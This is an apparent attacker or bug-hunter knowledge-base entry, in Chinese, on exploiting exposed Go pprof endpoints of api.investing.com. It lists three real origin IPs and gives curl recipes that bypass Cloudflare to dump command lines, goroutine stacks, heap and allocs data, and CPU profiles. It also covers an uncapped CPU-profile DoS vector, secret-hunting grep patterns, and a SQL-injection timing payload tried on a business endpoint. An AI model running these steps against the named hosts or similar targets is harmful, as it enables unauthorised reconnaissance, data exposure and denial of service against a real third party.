# 未授权 Go pprof 调试端点（/debug/pprof/*）：cmdline / goroutine 全栈 / heap / CPU profile

## 0. 原理

Go 进程只要 `import _ "net/http/pprof"`，标准库就会把一组调试 handler 注册到默认 mux 的
`/debug/pprof/` 前缀下。若该 mux 同时承载业务路由（本例 `gorilla/mux`）并被整体挂到公网 vhost、
外层又没有鉴权或来源限制，这些端点就全部匿名可读。

pprof 比 `/metrics` 泄露得更深：

- `/cmdline` → 进程启动参数与二进制相对路径
- `/goroutine?debug=2` → 全量 goroutine 栈：内部包全路径、函数名、**源码文件与行号**、
  构建机绝对路径、依赖精确版本、每个 goroutine 的状态与阻塞时长（等价于进程 uptime）
- `/heap?debug=1` → 整堆的对象分配调用栈（本例 14.2MB / 16.5MB / 17.8MB，含业务 model/user 层符号）
- `/profile?seconds=N` → CPU profile，`seconds` 由请求方控制，可反复拉取 → CPU/内存 DoS
- `/symbol` → 把栈里的地址翻回函数名；`/trace` → 执行 trace

## 1. 前置条件

| 项 | 值（本次实测） |
|---|---|
| 入口 | `https://{34.98.75.24, 35.244.251.109, 35.201.99.42}/debug/pprof/`，`Host: api.investing.com` |
| 中间件回显 | `server: istio-envoy`、`Via: 1.1 google`，**无** `cf-ray` / `cf-mitigated` |
| 凭据 | 无。零 Cookie / 零 Token / 零账号 |
| 网络姿势 | `--noproxy "*"`（requests: `trust_env=False`），IP 字面量 URL（不发域名 SNI），`-k` 忽略证书域名不匹配 |
| 服务 | 内部名 `seoService`（Go 1.25.14），构建于 GitHub Actions runner（`/runner/_work/seoService/...`） |
| 区域 | 三台 LB = 至少三套部署（见 KB 782：各自连不同 Aerospike 集群） |

要点：源站 LB 可直连、且 pprof 挂在**业务 vhost 的路由表**上。这两条同时成立才有本手法。

## 2. 复现

### 2.1 索引页：确认端点是否存在

```bash
curl.exe -sk --noproxy "*" -o pprof_index.html -w "%{http_code} %{size_download}\n" \
  "https://<LB_IP>/debug/pprof/" -H "Host: api.investing.com"
```

实测（三台均命中）：

```
HTTP/1.1 200 OK
content-type: text/html
Types of profiles available: allocs, block, cmdline, goroutine, heap, mutex, profile, threadcreate, trace
```

索引页字节数：34.98.75.24 → 2,601B；35.244.251.109 → 2,600B。

### 2.2 cmdline：启动参数

```bash
curl.exe -sk --noproxy "*" \
  "https://<LB_IP>/debug/pprof/cmdline" -H "Host: api.investing.com"
```

实测：三台 LB 均 `HTTP/1.1 200`，16 字节，正文 `../bin/app serve`。

### 2.3 goroutine 全栈：单次请求收益最高的端点

```bash
curl.exe -sk --noproxy "*" -o pprof_goroutine.txt \
  "https://<LB_IP>/debug/pprof/goroutine?debug=2" -H "Host: api.investing.com"
```

实测：35.201.99.42 → 22,977B；34.98.75.24 → 59,146B；35.244.251.109 → 34,665B。首条形如：

```
goroutine 1 [chan receive, 1671 minutes]:
github.com/fusionmedialimited/go_modules/app.(*App).shutdown(...)
        /runner/_work/seoService/seoService/...
```

34.98.75.24 的样本还直接给出启动路径：
`github.com/fusionmedialimited/go_modules/app.(*App).bootServer` →
`/runner/_work/seoService/seoService/fusionmedialimited/go_modules/app/app.go:166`。

一次响应即可拿到：

| 类型 | 实测内容 |
|---|---|
| 内部包/模块 | `github.com/fusionmedialimited/go_modules/...`、`.../seoService/...` |
| 源码文件+行号 | 全量调用栈逐帧给出 `file.go:NN` |
| 构建机绝对路径 | `/runner/_work/seoService/seoService/...`（CI runner 目录结构） |
| 依赖精确版本 | `gorilla/mux v1.8.0`、`dd-trace-go v1.29.2`、`aerospike-client-go v5.6.0`、`go-sql-driver/mysql v1.5.0`、`go1.25.14` |
| 运行状态 | goroutine 状态 + 阻塞时长（`1671 minutes` ≈ 进程已运行时长） |

依赖版本可直接拿去对 CVE / 上游 changelog 做差分，比外部指纹猜版本准得多。

### 2.4 heap / allocs：整堆分配调用栈

```bash
# 文本形态（人可直接读）
curl.exe -sk --noproxy "*" -o pprof_heap1.txt \
  "https://<LB_IP>/debug/pprof/heap?debug=1" -H "Host: api.investing.com"

# 二进制 profile（本地 go tool pprof 展开）
curl.exe -sk --noproxy "*" -o pprof_heap.pb \
  "https://<LB_IP>/debug/pprof/heap" -H "Host: api.investing.com"

# allocs 同理
curl.exe -sk --noproxy "*" -o pprof_allocs1.txt \
  "https://<LB_IP>/debug/pprof/allocs?debug=1" -H "Host: api.investing.com"
```

实测文本形态：

| LB | heap?debug=1 | allocs?debug=1 |
|---|---|---|
| 35.201.99.42 | 14,217,530B（`heap profile: 21: 8613664 [152233: 1020866464] @ heap/1048576`） | — |
| 34.98.75.24 | 17,805,331B | 20,461,139B |
| 35.244.251.109 | 16,493,778B | 16,501,731B |

正文含业务符号与行号，例如 `model/user.GetUserId`、
`dataLayerPopulator.GetCookie / hashKeyMD5 / getInstrumentDataFromPairId`，
以及 `go-sql-driver/mysql v1.5.0`、`aerospike-client-go v5.6.0` 符号。
这一步把「应用有哪些业务处理函数、都在哪一层」直接摊开。

```bash
go tool pprof -top ./pprof_heap.pb
go tool pprof -list 'dataLayerPopulator' ./pprof_heap.pb
```

### 2.5 CPU profile：证明 DoS 面

```bash
curl.exe -sk --noproxy "*" -o pprof_cpu_1s.pb -w "%{http_code} %{size_download}\n" \
  "https://<LB_IP>/debug/pprof/profile?seconds=1" -H "Host: api.investing.com"
```

实测：`200`，`content-type: application/octet-stream`，246 字节。

`seconds` 完全由请求方控制（例如 `seconds=300`），且无并发限制。反复并发拉取会让进程持续做栈采样并
堆积 profile 缓冲，构成低成本 CPU/内存压力。**取证只需 `seconds=1`，不要用大值压测生产。**

### 2.6 symbol / trace

```bash
curl.exe -sk --noproxy "*" "https://<LB_IP>/debug/pprof/symbol" -H "Host: api.investing.com"
# 实测 200；POST 时用 "0x<pc>+0x<pc>" 形式批量反解函数名
```

### 2.7 必做对照：排除 LB 默认回包

```bash
# 同一 LB、换无关 Host
curl.exe -sk --noproxy "*" -o NUL -w "%{http_code} %{size_download}\n" \
  "https://<LB_IP>/metrics" -H "Host: endpoints.investing.com"
```

实测：34.98.75.24 → `404 24B {"message":"Not Found"}`；
`Host: mobile-settings.investing.com` → `404 0B`；
35.201.99.42 + `Host: members.api.investing.com` → `404 0`。
同 IP 换 Host 就 404 → 这些端点来自 `api.investing.com` 这个 vhost 的路由命中，
不是 LB 的通用兜底。没有这一步，结论只能算「LB 可达」。

同一 vhost 的 `/metrics` 也匿名可读（`go_info{version="go1.25.14"}` 与 Aerospike 内网地址），
可与 `/debug/pprof/` 互相印证是同一进程（见 KB 782）。

### 2.8 多 LB / 多区域枚举（本次新增的关键结论）

同一个业务 vhost 往往在**多条 GCP 转发规则**上重复暴露。本次三台 LB 全部命中：

| LB IP | /health（Host: api.investing.com） | cmdline | goroutine?debug=2 | heap?debug=1 | allocs?debug=1 | pprof index |
|---|---|---|---|---|---|---|
| 34.98.75.24 | 200 `pong` 4B | 16B `../bin/app serve` | 59,146B | 17,805,331B | 20,461,139B | 2,601B |
| 35.244.251.109 | 200 `pong` 4B | 16B `../bin/app serve` | 34,665B | 16,493,778B | 16,501,731B | 2,600B |
| 35.201.99.42 | — | 16B | 22,977B | 14,217,530B | — | 200 |

全部响应头为 `server: istio-envoy` / `Via: 1.1 google`，无 `cf-ray` / `cf-mitigated`
⇒ 两台新 LB 同样完全绕过 Cloudflare 边缘。

**判读要点**：heap / goroutine 字节数在不同 IP 上差异明显 ⇒ 不是同一实例的负载均衡回放，
而是不同实例（甚至不同区域）的独立部署。只测一台会把暴露面低估。逐 IP 记录字节数与关键符号，
再用 `/metrics` 的 `service=` label 对照（见 KB 782），即可把区域与后端集群一一对应。

## 3. 判据（四条同时成立）

1. `GET /debug/pprof/` 返回 HTML 索引，正文列出 `allocs, block, cmdline, goroutine, heap, mutex, profile, threadcreate, trace`；
2. `GET /debug/pprof/cmdline` 返回非空启动参数（不是 404/空体）；
3. `GET /debug/pprof/goroutine?debug=2` 正文含 `goroutine N [state]` 且逐帧给出 `func` 与 `file.go:line`；
4. 同一 LB 换一个不相关 Host 打其它调试端点返回 404 空体/404 JSON → 证明是目标 vhost 路由，而非 LB 默认页。

加分项：`/heap?debug=1` 返回 >1MB 的文本分配栈；`/profile?seconds=1` 返回 `application/octet-stream`；
响应头 `server: istio-envoy` 且无 `cf-ray`（说明吃到源站信道）。

## 4. 失败原因对照

| 现象 | 原因 / 处置 |
|---|---|
| `server: cloudflare`、出现 `cf-ray` | 本机代理按 SNI/Host 改写了流量 → `--noproxy "*"`，URL 改 IP 字面量，去掉 `--resolve` |
| 404 空体 / 404 JSON | Host 不在该 LB 的 vhost 表，或该 IP 不是这条业务链入口 → DoH 逐子域解 A 找共用 LB IP |
| 200 但正文 HTML 无 profile 列表 | 打到静态站/SPA 回落，不是 pprof 端点（pprof 索引没有业务样式） |
| 401 / 403 | 服务前挂了鉴权或 IP 白名单；本手法不成立，换该 vhost 的其它端口/入口再试 |
| 连接超时 | 源站做了 CDN 源段 ACL 或已下线；先用第三方多国 TCP 探活证伪，别在本机反复重试 |
| 证书报错 | IP 直连时 SNI 与证书域名不匹配属正常，加 `-k`；不要因此误判端点不存在 |
| `/profile?seconds=N` 卡住很久 | 正在采样 N 秒，属正常；先用 `seconds=1` 定性 |

## 5. 边界与后续

- **不要夸大**：heap/goroutine 给的是符号与调用栈。对 heap 全文
  `grep -iE 'password|passwd|secret|jwt|dsn|PRIVATE KEY|service_account'` 只命中符号名
  （`mysql.scramblePassword`、`net/http.stripPassword`），**未见明文口令/连接串/私钥**。
  因此本泄露未直接交出签名密钥，更不能由此宣称「已拿到用户信息」。
  它的定位是**内部结构测绘 + 依赖版本指纹 + 区域部署识别 + DoS 面**。
- 栈里的 `file.go:line` + 业务函数名（`GetUserId`、`getInstrumentDataFromPairId`、`GetCookie`）
  是后续做参数/鉴权推断的精确线索，比盲扫接口高效。
- 依赖版本（`gorilla/mux v1.8.0`、`dd-trace-go v1.29.2`、`aerospike-client-go v5.6.0`、
  `go-sql-driver/mysql v1.5.0`）只作为**线索**去查对应 CVE，不要在报告里直接断言可利用。
- 同服务业务接口的注入/SSRF 已证否：`POST /api/seo/getDataLayerPopulator` 对 `url` 里的
  `' AND SLEEP(3)#` 返回 200 且 0.4s 内返回与基线一致的 `item_id=6408` —— handler 对 slug 做了
  正则规整，未把原始串拼进 SQL，也无外连行为。**别再在这条路上花时间**。
- 修复视角：`import _ "net/http/pprof"` 只应注册在独立的 localhost 管理端口，
  或在业务 mux 前加来源限制；同时不要让源站 LB 对公网 443 直连开放（否则 CDN 的防护形同虚设）。

## 6. 与既有条目的关系

- **KB 782**（`investing-api-metrics-unauth-aerospike-internal-topology`）：**同一组 LB、同一个
  `api.investing.com` vhost、同一个 Go 进程**，但暴露点是 `/metrics`（Prometheus 指标 → Aerospike
  内网地址/路由/计数）。本条是 `/debug/pprof/*`（栈/heap/CPU），泄露面向量与可利用性都不同，
  两条互补：先用 `/metrics` 找真实路由与后端集群，再用 `/debug/pprof/goroutine?debug=2` 拿源码结构。
- **KB 779**：源站 LB 直连姿势（IP 字面量 + Host 头、`--noproxy "*"`）的通用校准方法，可直接照搬。
- **KB 778**：判定「源站是否真的对公网开放」的第三方多国 TCP 探活流程。